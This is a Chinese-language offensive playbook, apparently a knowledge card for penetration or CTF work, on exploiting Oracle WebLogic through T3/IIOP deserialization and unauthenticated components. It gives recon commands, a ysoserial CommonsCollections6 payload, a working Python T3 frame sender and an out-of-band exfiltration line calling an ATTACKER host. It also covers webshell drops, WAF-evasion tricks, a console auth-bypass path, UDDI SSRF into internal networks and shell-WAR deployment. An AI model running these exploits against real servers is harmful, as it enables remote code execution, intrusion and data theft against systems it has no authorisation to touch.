---
title: WebLogic T3/IIOP 协议与反序列化
categories: ["web"]
topics: ["T3 协议", "反序列化", "未授权访问", "IIOP"]
signals: ["weblogic", "t3://", "7001", "iiop", "wlserver"]
load_when: 目标端口 7001/7002 开放、响应头含 WebLogic，或需要判断 T3 握手与反序列化入口时
---

# WebLogic T3/IIOP 协议与反序列化

> **适用版本**：WebLogic 9.x ~ 14.1.2（T3 帧结构长期稳定，安全过滤开关随补丁演进）
> **最后更新**：2026-12-05
> **覆盖**：T3 协议握手、帧格式、反序列化入口面、未授权管理路径、补丁与版本差异、检测与利用思路
> **参考**：Oracle CPU 公告、WebLogic 官方文档、通用 T3 协议逆向资料

**目录**
- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

第一信号：目标开放 7001（管理/受管服务器默认 HttpAdmin 端口），HTTP 响应头出现 `Server: WebLogic Server`，或访问 `/console` 出现 WebLogic 登录页；`/uddiexplorer/` 未授权时直接返回 UDDI 查询页面。

5 分钟命令清单：

```bash
# 1. 端口与响应头
curl -sI http://TARGET:7001/console/login/LoginForm.jsp | head -20

# 2. T3 握手探测（发 T3 协议头，看是否返回 HELO/伪造响应）
printf 't3 12.2.1\nAS:255\nHL:19\nMS:10000000\nPU:t3://localhost:7001\n\n' | nc -w 5 TARGET 7001 | xxd | head -20

# 3. UDDI 未授权面
curl -s -o /dev/null -w '%{http_code}\n' http://TARGET:7001/uddiexplorer/SearchPublicRegistries.jsp

# 4. console 未授权（弱口令/默认口令先试）
curl -s -o /dev/null -w '%{http_code}\n' http://TARGET:7001/console/

# 5. 版本号泄露点
curl -s http://TARGET:7001/console/login/LoginForm.jsp | grep -o 'WebLogic Server Version:[^<]*'

# 6. IIOP 端口（部分版本同 7001，Corba 命名服务可枚举）
nmap -Pn -p 7001,7002,7003 --script weblogic-t3-info TARGET
```

| 现象 | 推断 |
| --- | --- |
| `/console` 返回 200 且可登录 | 默认口令/弱口令可尝试，拿到后台即可部署 WAR |
| `/uddiexplorer/SearchPublicRegistries.jsp` 返回 200 | UDDI 未授权，可做 SSRF 探测内网 |
| T3 握手返回 `HELO` 且含 `weblogic` 字样 | T3 通道可用，考虑反序列化入口 |
| 7001 返回 `404` 但 7002 返回 `200` | 受管服务器端口，管理面可能在 7002/7003 |
| 响应头带 `X-Powered-By: Servlet` 且无 WebLogic 标识 | 可能是反代，需按 T3 直连后端 |
| `/ws_utc/*` 可访问 | UDDI 组件相关未授权面，与 SSRF 组合 |
| 补丁后 T3 异常返回 `Incompatible` 或连接直接断开 | T3 反序列化黑名单生效，需换 IIOP 或别面 |

## 核心知识点

### T3 协议握手

T3 是 WebLogic 私有 RMI 传输协议，基于 TCP，默认端口 7001。客户端先发一段纯文本协议头，服务端回 `HELO:` 行，随后进入双向序列化流（`weblogic.rjvm` 帧）。

请求头格式（关键字段含义）：

```
t3 12.2.1            # 协议版本，跟目标版本对齐时兼容性最好
AS:255               # 客户端最大版本号
HL:19                # header length
MS:10000000          # max size，流最大字节数
PU:t3://host:7001    # provider URL，可写任意值
```

服务端响应示例：

```
HELO:10.3.6.0.false
10.3.6.0            # 服务端版本
1                   # 未知位
false               # 是否需要认证
```

握手完成后所有数据走 Java 序列化流，帧结构为 `length(4字节大端) + payload`，payload 内部为 `weblogic.rjvm.Response` / `Request` 对象。反序列化点就发生在服务端读取 `Request` 的阶段——如果 payload 是攻击者构造的任意序列化对象流，就会触发 `readObject`。

### 反序列化 gadget 面

三个典型注入点：

1. **T3 请求体**：发 `t3` 头后直接跟恶意 `ObjectOutputStream` 流（`ac ed 00 05` 开头）。服务端在 `weblogic.rjvm.ConnectionManager` 中 `readObject`，无黑名单或黑名单不全时即可利用。
2. **T3 回连（JNDI/localhost 回连）**：T3 握手时提交的 `PU` 字段可被服务端用于反向连接，形成"服务端连客户端"的 SSRF / 反序列化跳板。
3. **IIOP 通道**：`com.sun.corba.se.impl.orb.ORBImpl` 相关，走 `GIOP` 头（`GIOP` 四字节魔数），Corba 反序列化面在某些版本独立于 T3 黑名单。

gadget 依赖通常落在：`commons-collections`（3.1/3.2）、`commons-beanutils`、`c3p0`、`rome`、`javax.management.BadAttributeValueExpException`、`TemplatesImpl`。WebLogic 自带 `wlfullclient.jar`/`wlthint3client.jar`，其中 `com.tangosol.util.*`（Coherence）也常被当作链的一部分。

### 常见未授权路径

以下路径在默认部署中可能无鉴权（是否可达随版本与补丁变化，务必实测）：

| 路径 | 说明 |
| --- | --- |
| `/console/login/LoginForm.jsp` | 管理控制台登录页，泄露版本 |
| `/console/css/%252e%252e%252fconsole.portal` | 旧版路径穿越到 console |
| `/uddiexplorer/SearchPublicRegistries.jsp` | UDDI 查询，可发起 SSRF |
| `/uddiexplorer/SetupUDDIRegistry.jsp` | UDDI 配置页 |
| `/ws_utc/config.do` | UDDI 配置，部分版本可写 |
| `/bea_wls_internal/` | BEA 内部组件，含 `/bea_wls_internal/test.jsp` |
| `/wls-wsat/CoordinatorPortType` | WS-AT 组件，SOAP 反序列化入口 |
| `/wls-wsat/RegistrationPortTypeRPC` | 同上，POST SOAP 即可触发 |
| `/bea_wls_deployment_internal/` | 部署内部通道 |
| `/management/weblogic/latest/serverRuntime` | 管理 REST，部分版本需认证 |

`/wls-wsat/*` 是重要面：POST 一个携带序列化对象的 SOAP 体，服务端在 `wls-wsat` 应用中反序列化，历史黑名单未覆盖到该组件。检测方式是看路径是否返回 `500` 且响应体含 `CoordinatorPortType` 字样。

### 补丁与版本差异

不列举具体 CVE 编号，只描述演进规律：

- **2015 年后**：Oracle 开始为 T3 引入 `weblogic.security.disableUnsafeSerialization` 及黑名单（`ClassFilter`），但黑名单是"按已知 gadget 类名逐个加"，天然滞后。
- **2017~2019 年间**：多个 CPU 补丁集中于 `wls-wsat`、`bea_wls_internal`、`uddiexplorer` 组件的未授权面，部分补丁直接删除/禁用 UDDI 应用。
- **2020 年后**：引入 `weblogic.jndi.remote.referral` 相关限制、`T3` 默认 `serialization` 白名单、`IIOP` 默认关闭（`-Dweblogic.iiop.enabled=false`）。
- **2021 年后**：`-Dweblogic.DefaultResponseTimeout`、`-Dweblogic.rjvm.enableprotocolswitch` 等参数引入，T3 握手对 `PU` 字段校验加强。
- **2023 年后**：管理控制台默认不再对公网监听，`/console` 无 `Admin` 通道时 404；`Coherence` 组件默认不再随域启动。

判断补丁级别的实用方法：握手返回的版本串（如 `10.3.6.0`）只到主版本，需要看 `/console/login/LoginForm.jsp` 页脚或 `/management/weblogic/latest/domainRuntime`（若可达）的 `patchLevel`。

### 检测原理

T3 检测不要用"发一个 gadget 看是否回显命令"的方式——有副作用且易被 WAF 拦。安全做法：

1. 发合法握手头，确认返回 `HELO` → T3 通道存在。
2. 发一个**无害的**序列化对象流（如 `java.lang.Integer` 或自定义 `Serializable` 空对象），观察服务端是否正常回应或抛 `ClassNotFoundException`/`ClassCastException`。
3. 若抛 `ClassNotFoundException` 且异常栈里回显类名 → 说明服务端在反序列化，且该 class 不在黑名单，可进一步判断黑名单范围。
4. 若连接直接断开或返回 `Incompatible` → 黑名单/白名单已生效。

## 攻击链与解题流程

### Step 1：确认目标与版本

**目的**：确定是不是 WebLogic、什么版本、T3 是否可达。
**命令**：
```bash
curl -sI http://TARGET:7001/console/login/LoginForm.jsp
curl -s http://TARGET:7001/console/login/LoginForm.jsp | grep -i 'version'
```
**前提**：网络可达 7001。
**失败分支**：返回 404/403 → 试 7002、7003、80 端口，或用 `curl -sI` 看 `Server` 头是否仍为 WebLogic（可能是路径变了）。

### Step 2：探测未授权组件

**目的**：优先走低风险未授权面，能找到 UDDI / wls-wsat 就不必碰 T3 反序列化。
**命令**：
```bash
for p in /uddiexplorer/SearchPublicRegistries.jsp /ws_utc/config.do \
         /wls-wsat/CoordinatorPortType /bea_wls_internal/test.jsp \
         /management/weblogic/latest/serverRuntime; do
  echo -n "$p -> "; curl -s -o /dev/null -w '%{http_code}\n' "http://TARGET:7001$p"
done
```
**前提**：HTTP 层可达。
**失败分支**：全部 404 → 组件被裁掉，回归 T3/IIOP 直连。

### Step 3：T3 握手与序列化面确认

**目的**：确认 T3 通道真实存在且服务端在读序列化流。
**命令**：
```bash
printf 't3 12.2.1\nAS:255\nHL:19\nMS:10000000\nPU:t3://localhost:7001\n\n' \
  | timeout 5 nc TARGET 7001 | xxd | head
```
**前提**：目标未在前置 WAF 拦非 HTTP 流量。
**失败分支**：无响应/超时 → 前置是纯 HTTP 反代，T3 被封；只能走 HTTP 组件面。

### Step 4：构造利用链

**目的**：根据目标 classpath 选择 gadget 并生成 payload。
**命令**（以 ysoserial 为例，需本地 Java 环境）：
```bash
java -jar ysoserial.jar CommonsCollections6 'touch /tmp/p' > /tmp/payload.bin
# 用 T3 客户端包装后发送（见"工具与脚本模板"）
python3 t3_send.py TARGET 7001 /tmp/payload.bin
```
**前提**：已确认 T3 反序列化可用；目标 classpath 含对应 gadget 依赖。
**失败分支**：抛 `ClassNotFoundException` → 换 gadget；抛 `InvalidClassException`/黑名单类名 → 该链被封，换 `Coherence`/`Jdk7u21` 类链或改走 `wls-wsat`。

### Step 5：后利用与验证

**目的**：确认代码执行并取回证据。
**命令**：
```bash
# 无回显场景用带外或写文件
java -jar ysoserial.jar CommonsCollections6 'curl http://ATTACKER/$(id -u)' > /tmp/p.bin
python3 t3_send.py TARGET 7001 /tmp/p.bin
# 或在目标可写目录落 webshell 再访问
```
**前提**：目标出网或存在可访问的静态目录。
**失败分支**：不出网 → 改为写文件到 `/bea_wls_internal/` 或部署目录后 HTTP 访问；命令被 Java 安全策略拦 → 检查是否 `SecurityManager` 生效（罕见）。

## 常见变体与绕过

- **T3 协议版本伪造**：目标 12.x 时把请求头写成 `t3 10.3.6.0`，某些版本对低版本客户端放宽校验。
- **分片发送**：把序列化流拆成多次 `send`，绕过基于单包特征的 WAF 规则。
- **IIOP 通道**：T3 被封时走 `GIOP`，用 `nmap --script iiop` 或 Corba 客户端枚举命名服务。
- **`wls-wsat` SOAP 面**：不直接碰 T3，POST XML 里嵌序列化对象，绕过 T3 黑名单。
- **UDDI SSRF 组合**：`SearchPublicRegistries.jsp` 的 `operator` 参数可构造 `http://` 探测内网，配合 `rsp` 参数回显。
- **管理后台部署 WAR**：弱口令登录 console 后直接 Deploy 一个含 shell 的 WAR，绕开所有反序列化限制。
- **路径穿越 console**：`/console/css/%252e%252e%252fconsole.portal` 类双重编码路径，旧版可绕过 console 鉴权。
- **Coherence 组件**：`/management/coherence/cluster` 或 T3 内 `com.tangosol.*` 对象，部分补丁未覆盖。

## 工具与脚本模板

### 依赖与版本

| 工具 | 用途 | 版本/备注 |
| --- | --- | --- |
| `ysoserial` | 生成 Java 反序列化 payload | 0.0.6 及以上，需 JDK 8 |
| `nmap` | 端口与 `weblogic-t3-info` 脚本 | 7.9x |
| `wlthint3client.jar` | 构造标准 T3 客户端 | 从目标版本安装包提取，版本要对齐 |
| `python3 + pwntools` | 手工构造帧 | 用于无 Java 环境的场景 |
| `Burp + WebLogic 插件** | HTTP 组件面手工测试 | 插件版随 Burp 版本 |

`wlthint3client.jar` 是官方瘦客户端，含 `weblogic.rjvm` 与 `weblogic.jndi`，用它发 T3 最稳；版本不对齐时握手会失败，此时退回手工构造帧。

### T3 帧发送脚本（Python，最小可用）

```python
import socket, struct, sys

def send_t3(host, port, payload_file, version=b'12.2.1'):
    with open(payload_file, 'rb') as f:
        body = f.read()
    s = socket.create_connection((host, port), timeout=8)
    hdr = (b't3 ' + version + b'\nAS:255\nHL:19\nMS:10000000\n'
           b'PU:t3://localhost:%d\n\n' % port)
    s.sendall(hdr)
    hello = s.recv(1024)
    print('[handshake]', hello[:120])
    if b'HELO' not in hello:
        print('[!] no HELO, target may not speak T3')
        return
    # 帧：4 字节大端长度 + 内容
    s.sendall(struct.pack('>I', len(body)) + body)
    try:
        resp = s.recv(4096)
        print('[resp]', resp[:200])
    except socket.timeout:
        print('[!] timeout after send (possible blind exec)')

if __name__ == '__main__':
    send_t3(sys.argv[1], int(sys.argv[2]), sys.argv[3])
```

### UDDI SSRF 探测

```bash
# 探测内网 80 端口是否开放（rsp 参数控制回显格式）
curl -s "http://TARGET:7001/uddiexplorer/SearchPublicRegistries.jsp?operator=http://10.0.0.1:80&rdoSearch=name&txtSearchname=sdf&txtSearchkey=&txtSearchfor=&selfor=Business+location&btnSubmit=Search"
# 响应含 "Response Time" 或 "IOException" 可区分端口开放/关闭
```

## 易错点与验证

| 易错点 | 症状 | 验证方法 |
| --- | --- | --- |
| 把 T3 握手成功当成反序列化可用 | HELO 返回正常，但发 payload 无任何反应 | 发一个必然抛异常的类名，看是否回显 `ClassNotFoundException` |
| 协议版本不匹配 | 握手直接断开或返回乱码 | 按目标版本改 `t3 X.Y.Z` 行，逐版本试 |
| 误判 UDDI 未授权 | 返回 200 但是登录页 HTML | 看响应体是否含 `SearchPublicRegistries` 表单字段 |
| 用 HTTP 工具测 T3 | Burp 里看不到 T3 响应 | T3 是裸 TCP，必须用 nc/socket 脚本 |
| payload 被分片重组破坏 | 服务端报 `EOFException` | 一次性 `sendall` 整帧，或确保帧长度字段准确 |
| 忽略 `MS` 字段上限 | 大 payload 被拒 | 调大 `MS:10000000`，但别超目标堆限制 |
| 把 7002 当管理口 | 7002 无 console | 7002 通常是 SSL 监听，admin 在 7001/7003 |
| 命令执行无回显就判失败 | 没看到输出 | 用带外 DNS/HTTP 或写文件后访问验证 |

## 进阶方向

- **T3 帧级逆向**：抓 `wlthint3client` 与真实服务端的流量，比对 `weblogic.rjvm.Request` 的字段布局，理解 `MS`/`HL`/`AS` 之外还有哪些头部字段影响路由。
- **黑名单枚举**：写脚本批量发不同类名的序列化对象，根据异常类型绘制目标黑名单范围，比盲试 gadget 高效。
- **Coherence 链**：`com.tangosol.coherence.servlet.*` 相关对象在部分版本绕过 T3 过滤，值得单独研究。
- **IIOP 深挖**：`GIOP` 层的 `LocateRequest`/`Request` 结构与 Java IDL 的映射，T3 全封时是主要替代通道。
- **管理 REST 面**：`/management/weblogic/latest/*` 在开启 `RestfulManagementServices` 后暴露大量运维接口，弱口令下有部署能力。
- **补丁差分**：对比相邻 CPU 的 `weblogic.jar` 中 `ClassFilter` 常量池变化，可推断新增黑名单类。

## 参考来源

1. Oracle Critical Patch Updates, Security Alerts and Bulletins — https://www.oracle.com/security-alerts/（访问于 2026-12-05）
2. Oracle WebLogic Server Documentation — https://docs.oracle.com/en/middleware/standalone/weblogic-server/（访问于 2026-12-05）
3. Oracle WebLogic Server T3 Protocol Whitepaper（历史文档）— https://www.oracle.com/technetwork/middleware/weblogic/overview/（访问于 2026-12-05）
4. ysoserial - Java deserialization payload generator — https://github.com/frohoff/ysoserial（访问于 2026-12-05）
5. Nmap NSE weblogic-t3-info — https://nmap.org/nsedoc/scripts/weblogic-t3-info.html（访问于 2026-12-05）
6. CVE Details - Oracle WebLogic Server — https://www.cvedetails.com/vendor/93/Oracle.html（访问于 2026-12-05）
7. WebLogic 安全加固指南（Oracle 官方）— https://docs.oracle.com/en/middleware/standalone/weblogic-server/14.1.1/wlsse/（访问于 2026-12-05）
8. Java 反序列化利用链综述（安全社区）— https://github.com/GrrrDog/Java-Deserialization-Cheat-Sheet（访问于 2026-12-05）
9. Weblogic 漏洞环境（vulhub）— https://github.com/vulhub/vulhub/tree/master/weblogic（访问于 2026-12-05）
